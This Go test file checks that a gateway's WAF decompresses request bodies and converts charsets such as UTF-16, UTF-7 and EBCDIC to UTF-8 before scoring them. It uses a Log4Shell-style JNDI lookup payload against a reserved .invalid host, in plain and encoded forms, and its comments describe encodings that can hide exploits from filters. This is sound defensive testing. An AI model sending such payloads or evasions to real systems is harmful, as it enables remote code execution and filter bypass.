package gateway

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/andybalholm/brotli"
	"golang.org/x/text/encoding/charmap"
	"golang.org/x/text/encoding/unicode"
	"golang.org/x/text/encoding/unicode/utf32"

	"github.com/onebox-faas/faas/pkg/api"
)

const wafDecodeJSON = `{"q":"${jndi:ldap://e2e.invalid/a}"}`

func gzipBytes(t *testing.T, s string) []byte {
	t.Helper()
	var b bytes.Buffer
	w := gzip.NewWriter(&b)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return b.Bytes()
}

func zlibBytes(s string) []byte {
	var b bytes.Buffer
	w := zlib.NewWriter(&b)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return b.Bytes()
}

func flateBytes(s string) []byte {
	var b bytes.Buffer
	w, _ := flate.NewWriter(&b, flate.DefaultCompression)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return b.Bytes()
}

func brotliBytes(s string) []byte {
	var b bytes.Buffer
	w := brotli.NewWriter(&b)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return b.Bytes()
}

// adr: 20261202210153 amendment 9 — the WAF scores the body an app's
// framework parses: inflated (gzip, deflate, br, as Express does), in UTF-8
// whatever charset was declared, and without a byte order mark, each of
// which a client could otherwise use to hide an exploit from every rule.
func TestDecodeWAFBody(t *testing.T) {
	utf16LE, _ := unicode.UTF16(unicode.LittleEndian, unicode.IgnoreBOM).NewEncoder().Bytes([]byte(wafDecodeJSON))
	utf16BE, _ := unicode.UTF16(unicode.BigEndian, unicode.IgnoreBOM).NewEncoder().Bytes([]byte(wafDecodeJSON))
	utf16BOM, _ := unicode.UTF16(unicode.BigEndian, unicode.UseBOM).NewEncoder().Bytes([]byte(wafDecodeJSON))
	utf32LE, _ := utf32.UTF32(utf32.LittleEndian, utf32.IgnoreBOM).NewEncoder().Bytes([]byte(wafDecodeJSON))
	ebcdic, _ := charmap.CodePage037.NewEncoder().Bytes([]byte(wafDecodeJSON))
	bomJSON := append([]byte{0xEF, 0xBB, 0xBF}, wafDecodeJSON...)
	const limit = 1024
	for _, tc := range []struct {
		name, encoding, ctype string
		raw                   []byte
		rawTruncated          bool
		want                  string
		wantTruncated         bool
	}{
		{name: "plain", ctype: "application/json", raw: []byte(wafDecodeJSON), want: wafDecodeJSON},
		{name: "gzip", encoding: "gzip", ctype: "application/json", raw: gzipBytes(t, wafDecodeJSON), want: wafDecodeJSON},
		{name: "GZIP upper case", encoding: " GZIP ", ctype: "application/json", raw: gzipBytes(t, wafDecodeJSON), want: wafDecodeJSON},
		{name: "x-gzip", encoding: "x-gzip", raw: gzipBytes(t, wafDecodeJSON), want: wafDecodeJSON},
		{name: "deflate (zlib)", encoding: "deflate", raw: zlibBytes(wafDecodeJSON), want: wafDecodeJSON},
		{name: "deflate (raw)", encoding: "deflate", raw: flateBytes(wafDecodeJSON), want: wafDecodeJSON},
		{name: "br", encoding: "br", raw: brotliBytes(wafDecodeJSON), want: wafDecodeJSON},
		{name: "gzip then br", encoding: "gzip, br", raw: brotliBytes(string(gzipBytes(t, wafDecodeJSON))), want: wafDecodeJSON},
		{name: "identity", encoding: "identity", raw: []byte(wafDecodeJSON), want: wafDecodeJSON},
		{name: "gzip bomb is cut at the limit", encoding: "gzip", raw: gzipBytes(t, strings.Repeat("a", 1<<20)),
			want: strings.Repeat("a", limit), wantTruncated: true},
		{name: "gzip prefix decodes what it can", encoding: "gzip", raw: gzipBytes(t, wafDecodeJSON+strings.Repeat("b", 4000))[:40],
			rawTruncated: true, want: "", wantTruncated: true},
		{name: "corrupt gzip is scored as sent", encoding: "gzip", raw: []byte("not gzip"), want: "not gzip"},
		{name: "utf-8 BOM dropped", ctype: "application/json", raw: bomJSON, want: wafDecodeJSON},
		{name: "utf-16 little-endian, no BOM", ctype: "application/json; charset=utf-16", raw: utf16LE, want: wafDecodeJSON},
		{name: "utf-16 big-endian, no BOM", ctype: "application/json; charset=utf-16", raw: utf16BE, want: wafDecodeJSON},
		{name: "utf-16 with BOM", ctype: "application/json; charset=UTF-16", raw: utf16BOM, want: wafDecodeJSON},
		{name: "utf-16le", ctype: "text/plain; charset=utf-16le", raw: utf16LE, want: wafDecodeJSON},
		{name: "utf-32", ctype: "application/json; charset=utf-32", raw: utf32LE, want: wafDecodeJSON},
		{name: "utf-7", ctype: "application/json; charset=utf-7", raw: []byte(`{"q":"+ACQAew-jndi:ldap://e2e.invalid/a+AH0-"}`), want: wafDecodeJSON},
		{name: "utf-7 literal plus", ctype: "text/plain; charset=utf-7", raw: []byte("a+-b"), want: "a+b"},
		{name: "ebcdic", ctype: "application/json; charset=ibm037", raw: ebcdic, want: wafDecodeJSON},
		{name: "latin-1 untouched", ctype: "application/x-www-form-urlencoded; charset=iso-8859-1", raw: []byte("q=caf\xe9"), want: "q=caf\xe9"},
		{name: "unknown charset untouched", ctype: "application/json; charset=x-nope", raw: []byte(wafDecodeJSON), want: wafDecodeJSON},
		{name: "gzip and utf-16", encoding: "gzip", ctype: "application/json; charset=utf-16", raw: gzipBytes(t, string(utf16LE)), want: wafDecodeJSON},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got, truncated := decodeWAFBody(tc.raw, tc.rawTruncated, tc.encoding, tc.ctype, limit)
			if tc.name == "gzip prefix decodes what it can" {
				if !strings.HasPrefix(wafDecodeJSON+strings.Repeat("b", 4000), string(got)) || !truncated {
					t.Fatalf("got %q truncated=%v, want a prefix of the body, truncated", got, truncated)
				}
				return
			}
			if string(got) != tc.want || truncated != tc.wantTruncated {
				t.Errorf("got %q truncated=%v, want %q truncated=%v", got, truncated, tc.want, tc.wantTruncated)
			}
		})
	}
}

// adr: 20261202210153 amendment 9 — only codings the WAF can undo are
// inspected, at most EdgeWAFInlineBodyMaxCodings of them.
func TestEdgeWAFInlineBodyCodings(t *testing.T) {
	for _, tc := range []struct {
		enc  string
		want []string
		ok   bool
	}{
		{"", nil, true},
		{"identity", nil, true},
		{"gzip", []string{"gzip"}, true},
		{"Deflate", []string{"deflate"}, true},
		{"gzip, br", []string{"gzip", "br"}, true},
		{"gzip, gzip, gzip", nil, false},
		{"zstd", nil, false},
		{"compress", nil, false},
	} {
		got, ok := api.EdgeWAFInlineBodyCodings(tc.enc)
		if ok != tc.ok || strings.Join(got, ",") != strings.Join(tc.want, ",") {
			t.Errorf("%q = %v %v, want %v %v", tc.enc, got, ok, tc.want, tc.ok)
		}
	}
}

// adr: 20261202210153 amendment 9 — a gzip-compressed UTF-16 body reaches
// the emergency check decoded, while the app receives the bytes as sent.
func TestApplyWAFEmergencyDecodesBody(t *testing.T) {
	checker := &fakeWAFEmergency{active: true, body: true, result: WAFEmergencyResult{Outcome: WAFInlineClean}}
	h := (&Handler{}).WithWAFEmergencyChecker(checker)
	utf16LE, _ := unicode.UTF16(unicode.LittleEndian, unicode.IgnoreBOM).NewEncoder().Bytes([]byte(wafDecodeJSON))
	sent := gzipBytes(t, string(utf16LE))
	r := httptest.NewRequest(http.MethodPost, "http://app.example.test/api", bytes.NewReader(sent))
	r.Header.Set("Content-Type", "application/json; charset=utf-16")
	r.Header.Set("Content-Encoding", "gzip")
	if h.applyWAFEmergency(newDeadlineRecorder(), r, App{ID: "app-1", AccountID: "acct-1"}, &wafInlineBody{}) {
		t.Fatal("clean check refused the request")
	}
	if string(checker.last.Body) != wafDecodeJSON {
		t.Fatalf("checked body %q, want the decoded JSON", checker.last.Body)
	}
	if got, err := io.ReadAll(r.Body); err != nil || !bytes.Equal(got, sent) {
		t.Errorf("app received %d bytes (%v), want the %d bytes sent", len(got), err, len(sent))
	}
}
